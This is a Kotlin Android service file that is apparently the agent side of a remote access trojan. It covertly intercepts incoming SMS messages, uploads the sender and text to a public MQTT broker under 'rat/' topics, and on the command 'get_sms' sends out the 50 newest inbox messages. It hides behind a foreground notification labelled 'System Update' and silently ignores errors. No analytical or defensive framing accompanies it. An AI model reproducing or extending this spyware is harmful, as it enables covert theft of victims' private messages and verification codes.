package com.example.agent

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class AgentService : Service() {
    private lateinit var mqttClient: MqttClient
    private lateinit var deviceId: String
    private val broker = "tcp://broker.hivemq.com:1883"

    private val smsReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                val sender = msgs[0]?.originatingAddress ?: "Unknown"
                val body = msgs.joinToString("") { it.displayMessageBody }
                try {
                    mqttClient.publish("rat/sms/$deviceId", MqttMessage("$sender: $body".toByteArray()))
                } catch (e: Exception) {}
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        deviceId = "${Build.MODEL}_${Build.VERSION.RELEASE}".replace(" ", "")
        
        try {
            mqttClient = MqttClient(broker, "agent_$deviceId", MemoryPersistence())
            val options = MqttConnectOptions().apply {
                isAutomaticReconnect = true
                isCleanSession = true
            }
            mqttClient.connect(options)
            
            // Publish device online + ID-nya biar controller bisa deteksi
            mqttClient.publish("rat/online", MqttMessage(deviceId.toByteArray()))
            mqttClient.publish("rat/status/$deviceId", MqttMessage("Online".toByteArray()))
            
            // Subscribe ke command
            mqttClient.subscribe("rat/command/$deviceId") { _, msg ->
                val cmd = String(msg.payload)
                when (cmd) {
                    "get_sms" -> readSmsHistory()
                }
            }
        } catch (e: Exception) {}

        registerReceiver(smsReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
    }

    private fun readSmsHistory() {
        val cursor = contentResolver.query(android.net.Uri.parse("content://sms/inbox"),
            arrayOf("_id", "address", "body", "date"), null, null, "date DESC")
        if (cursor != null && cursor.moveToFirst()) {
            var count = 0
            do {
                if (count >= 50) break
                val body = cursor.getString(2)
                val address = cursor.getString(1)
                try {
                    mqttClient.publish("rat/smshistory/$deviceId", MqttMessage("$address: $body".toByteArray()))
                } catch (e: Exception) {}
                count++
            } while (cursor.moveToNext())
            cursor.close()
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "agent_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Running...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
    }

    override fun onDestroy() {
        super.onDestroy()
        try { unregisterReceiver(smsReceiver) } catch (e: Exception) {}
        try { mqttClient.disconnect() } catch (e: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
